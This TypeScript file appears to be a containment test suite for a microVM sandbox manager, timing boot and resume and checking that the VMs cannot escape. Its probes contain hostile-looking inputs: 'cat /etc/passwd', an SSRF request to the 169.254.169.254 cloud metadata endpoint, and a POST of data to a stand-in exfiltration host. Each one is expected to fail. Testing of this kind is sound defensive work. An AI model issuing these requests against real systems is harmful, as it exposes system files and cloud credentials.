import { performance } from "node:perf_hooks";

import { SandboxManager } from "../../capabilities/index.js";

import type { VerificationGateResult } from "../types/verification_gate_result.js";

export async function runSandboxContainmentSuite(): Promise<VerificationGateResult> {
  await Promise.resolve();
  const startMs = performance.now();
  const manager = new SandboxManager({ multiTenantProd: true });
  manager.prewarmPool(200, "firecracker-microvm");

  const bootLatencies: number[] = [];
  const resumeLatencies: number[] = [];
  let hostEscapeLeaks = 0;
  let egressLeaks = 0;

  for (let idx = 0; idx < 200; idx += 1) {
    const acquired = manager.acquireSandbox({
      tenantId: `tenant_${idx % 10}`,
      runId: `sbx_run_${idx}`,
      computeIsolation: "firecracker-microvm",
      allowedDomains: ["status.cloud-provider.example"],
      defaultEgressPolicy: "deny-all",
    });
    if (!acquired.ok) {
      hostEscapeLeaks += 1;
      continue;
    }
    bootLatencies.push(acquired.value.bootLatencyMs);

    const writeOk = manager.executeCommand({
      sandboxId: acquired.value.sandboxId,
      command: "echo workspace-ready",
      writeFile: { path: "state.txt", content: `run-${idx}` },
    });
    if (!writeOk.ok) {
      hostEscapeLeaks += 1;
    }

    const paused = manager.pauseAndSnapshot(acquired.value.sandboxId);
    if (paused.ok) {
      const resumed = manager.resumeFromSnapshot(paused.value.snapshot.snapshotId);
      if (resumed.ok) {
        resumeLatencies.push(resumed.value.resumeMs);
      }
    }

    // Adversarial breakout & SSRF probes
    const escapeAttempt = manager.executeCommand({
      sandboxId: acquired.value.sandboxId,
      command: "cat /etc/passwd",
    });
    if (escapeAttempt.ok) {
      hostEscapeLeaks += 1;
    }

    const ssrfAttempt = manager.requestEgress({
      sandboxId: acquired.value.sandboxId,
      url: "https://169.254.169.254/latest/meta-data/",
      method: "GET",
    });
    if (ssrfAttempt.ok) {
      egressLeaks += 1;
    }

    const unapprovedDomain = manager.requestEgress({
      sandboxId: acquired.value.sandboxId,
      url: "https://evil-exfil.example/steal",
      method: "POST",
      body: "data",
    });
    if (unapprovedDomain.ok) {
      egressLeaks += 1;
    }
  }

  const sharedContainerRejected = !manager.acquireSandbox({
    tenantId: "tenant-1",
    runId: "shared_probe",
    computeIsolation: "shared-container",
  }).ok;

  const sortedBoot = bootLatencies.toSorted((a, b) => a - b);
  const sortedResume = resumeLatencies.toSorted((a, b) => a - b);
  const p95BootMs = sortedBoot[Math.floor(sortedBoot.length * 0.95)] ?? 999;
  const p95ResumeMs = sortedResume[Math.floor(sortedResume.length * 0.95)] ?? 999;

  const passed =
    p95BootMs <= 200 &&
    p95ResumeMs <= 25 &&
    hostEscapeLeaks === 0 &&
    egressLeaks === 0 &&
    sharedContainerRejected;

  return {
    gateName: "MicroVM sandbox cold start, resume, and egress containment",
    passed,
    targetMetric: "200 VMs: boot p95 <= 200 ms, resume p95 <= 25 ms, 0 escapes/SSRF leaks",
    observedMetric: `p95Boot=${p95BootMs.toFixed(3)}ms, p95Resume=${p95ResumeMs.toFixed(3)}ms, hostLeaks=${hostEscapeLeaks}, egressLeaks=${egressLeaks}`,
    durationMs: Number((performance.now() - startMs).toFixed(2)),
  };
}
